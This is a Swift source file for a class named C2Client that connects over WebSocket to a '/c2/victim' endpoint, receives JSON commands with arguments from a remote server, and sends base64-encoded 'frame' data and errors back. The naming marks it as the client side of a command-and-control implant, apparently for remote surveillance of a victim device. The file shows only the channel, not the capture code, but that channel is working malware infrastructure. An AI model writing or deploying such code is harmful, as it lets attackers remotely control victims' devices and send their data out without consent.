import Foundation

final class C2Client: NSObject, URLSessionWebSocketDelegate {

    var onCommand: ((String, [String: Any]) -> Void)?
    private var task: URLSessionWebSocketTask?
    private var session: URLSession!
    private let token: String
    private let base: String

    init(token: String, base: String) {
        self.token = token
        self.base = base
        super.init()
        self.session = URLSession(configuration: .default, delegate: self, delegateQueue: nil)
    }

    func connect() {
        let wsBase = base.replacingOccurrences(of: "http", with: "ws")
        guard let url = URL(string: "\(wsBase)/c2/victim?token=\(token)") else { return }
        task = session.webSocketTask(with: url)
        task?.resume()
        receive()
    }

    private func receive() {
        task?.receive { [weak self] result in
            switch result {
            case .success(let msg):
                if case .string(let text) = msg,
                   let data = text.data(using: .utf8),
                   let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
                    let cmd = obj["command"] as? String ?? ""
                    let args = obj["args"] as? [String: Any] ?? [:]
                    self?.onCommand?(cmd, args)
                }
                self?.receive()
            case .failure:
                break
            }
        }
    }

    func sendFrame(_ b64: String, command: String) {
        let obj: [String: Any] = ["type": "frame", "command": command, "data": b64]
        guard let data = try? JSONSerialization.data(withJSONObject: obj),
              let text = String(data: data, encoding: .utf8) else { return }
        task?.send(.string(text)) { _ in }
    }

    func sendError(_ message: String, command: String) {
        let obj: [String: Any] = ["type": "error", "command": command, "message": message]
        guard let data = try? JSONSerialization.data(withJSONObject: obj),
              let text = String(data: data, encoding: .utf8) else { return }
        task?.send(.string(text)) { _ in }
    }
}